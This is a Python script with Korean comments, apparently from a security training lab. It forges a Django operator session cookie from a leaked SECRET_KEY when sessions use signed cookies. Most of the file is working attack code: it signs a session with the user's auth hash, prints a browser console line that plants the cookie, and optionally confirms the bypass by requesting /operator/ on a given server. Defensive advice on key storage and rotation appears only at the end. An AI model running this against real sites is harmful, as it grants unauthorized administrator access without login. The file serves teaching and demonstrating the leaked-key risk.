# 유출된 SECRET_KEY 로 '운영자 세션 쿠키'를 위조하는 데모.
#
# 배경: 이 랩은 세션을 '서명 쿠키'(signed_cookies)로 저장한다. 세션 전체가 SECRET_KEY 로
#       서명되어 쿠키에 담긴다. 따라서 SECRET_KEY 가 Git 이력 등으로 유출되면, 공격자는
#       서버에 로그인하지 않고도 '유효한 운영자 세션 쿠키'를 스스로 만들 수 있다.
#       (DB 세션이었다면 SECRET_KEY 만으로는 위조가 불가능하다 — 서명 쿠키라서 레버가 된다.)
#
# 동작:
#   1) 유출된 SECRET_KEY 로 서명하여 운영자(operator) 인증 세션 쿠키 값을 만든다.
#   2) (옵션) 그 쿠키로 실제 서버의 /operator/ 에 접근해 '로그인 없이' 열리는지 확인한다.
#   3) 결과를 증거 파일로 남긴다.
#
# 사용:
#   python scripts/secret_key_demo.py
#   python scripts/secret_key_demo.py --url http://127.0.0.1:8000     # 라이브 검증까지
#   python scripts/secret_key_demo.py --secret-key <git 에서 찾은 값>
#
# 참고: 세션 인증 해시(get_session_auth_hash)는 '사용자 비밀번호 해시 + SECRET_KEY' 로
#       계산된다. 이 랩에서 사용자 해시는 db.sqlite3(§DB 유출)에서, SECRET_KEY 는 Git 에서
#       얻는다 — 두 유출이 합쳐져 '로그인 없는 운영자 권한'이 된다.
import argparse
import os
import sys
from datetime import datetime

LEAKED_DEFAULT = "django-insecure-lab-2019-committed-by-mistake"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--secret-key", default=os.environ.get("LAB_LEAKED_SECRET_KEY", LEAKED_DEFAULT),
                    help="유출된 SECRET_KEY (기본: Git 에 노출된 값)")
    ap.add_argument("--username", default="operator")
    ap.add_argument("--settings", default=os.environ.get("DJANGO_SETTINGS_MODULE",
                                                         "config.settings.vulnerable"))
    ap.add_argument("--url", default="", help="주면 그 서버 /operator/ 에 위조 쿠키로 접근 검증")
    ap.add_argument("--evidence-dir",
                    default=os.environ.get("LAB_MEDIA_ROOT",
                                           os.path.join(os.path.dirname(__file__), "..", "shared", "uploads")))
    args = ap.parse_args()

    # 프로젝트 루트를 import 경로에 올리고 Django 를 띄운다(사용자/해시 조회에 필요).
    sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))
    os.environ["DJANGO_SETTINGS_MODULE"] = args.settings
    import django
    django.setup()

    from django.conf import settings
    from django.contrib.auth import (get_user_model, SESSION_KEY,
                                      BACKEND_SESSION_KEY, HASH_SESSION_KEY)
    from importlib import import_module

    lines = []

    def say(s=""):
        print(s)
        lines.append(s)

    say("====== SECRET_KEY 유출 → 운영자 세션 위조 ======")
    say("시간: " + datetime.now().isoformat())
    say("세션 방식: " + settings.SESSION_ENGINE)
    say("위조에 사용할 (유출) 키: " + args.secret_key)
    say("")

    if "signed_cookies" not in settings.SESSION_ENGINE:
        say("[주의] 세션이 서명 쿠키가 아니다 → SECRET_KEY 만으로는 세션 위조가 불가능하다.")
        say("       (이 랩은 signed_cookies 를 쓰도록 설정되어 있어야 한다.)")
        say("")

    # 유출된 키로 '교체'해서 서명·인증 해시를 계산한다(= 유출 키로 서명하는 상황 재현).
    settings.SECRET_KEY = args.secret_key

    User = get_user_model()
    try:
        u = User.objects.get(username=args.username)
    except User.DoesNotExist:
        say("[실패] 사용자 없음: " + args.username)
        save(args, lines)
        return

    engine = import_module(settings.SESSION_ENGINE)
    s = engine.SessionStore()
    s[SESSION_KEY] = str(u.pk)
    s[BACKEND_SESSION_KEY] = "django.contrib.auth.backends.ModelBackend"
    s[HASH_SESSION_KEY] = u.get_session_auth_hash()   # 비밀번호 해시 + SECRET_KEY 로 계산
    s.save()
    cookie = s.session_key

    say("[위조] 로그인 없이 만든 운영자 세션 쿠키:")
    say("  sessionid=" + cookie)
    say("")
    say("공격자 브라우저 콘솔에 넣으면 운영자로 접근된다:")
    say('  document.cookie = "sessionid=' + cookie + '; path=/"')

    # 라이브 검증: 서버가 이 쿠키를 받아들여 로그인 없이 운영자 화면을 주는지 확인한다.
    if args.url:
        say("")
        base = args.url.rstrip("/")
        say("--- 라이브 검증: " + base + "/operator/ ---")
        import urllib.request
        import urllib.error

        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k):
                return None  # 리다이렉트를 따라가지 않고 그대로 본다

        opener = urllib.request.build_opener(NoRedirect)
        req = urllib.request.Request(base + "/operator/",
                                     headers={"Cookie": "sessionid=" + cookie})
        try:
            resp = opener.open(req, timeout=10)
            say("HTTP 상태: %s (200 = 로그인 없이 운영자 페이지 열림 → 위조 성립)" % resp.getcode())
        except urllib.error.HTTPError as e:
            if e.code in (301, 302):
                loc = e.headers.get("Location", "")
                if "login" in loc:
                    say("HTTP %s → %s (로그인 페이지로 리다이렉트 = 위조 실패: 키 교체됨)" % (e.code, loc))
                else:
                    say("HTTP %s → %s" % (e.code, loc))
            else:
                say("HTTP 오류: %s" % e.code)
        except Exception as e:
            say("검증 요청 실패: " + str(e))

    say("")
    say("방어: ① SECRET_KEY 를 커밋하지 않기(.env/시크릿 매니저 + 스캐너)")
    say("      ② 노출 시 '교체(rotate)' — DJANGO_SECRET_KEY 재발급 후 재기동하면")
    say("         과거 키로 서명·위조한 쿠키는 전부 무효가 된다.")
    save(args, lines)


# 증거 파일로 저장
def save(args, lines):
    folder = os.path.join(args.evidence_dir, "_evidence")
    os.makedirs(folder, exist_ok=True)
    name = "session_forge_" + datetime.now().strftime("%Y%m%d_%H%M%S") + ".txt"
    path = os.path.join(folder, name)
    with open(path, "w", encoding="utf-8") as fp:
        fp.write("\n".join(lines))
    print("[증거] " + path)


if __name__ == "__main__":
    main()
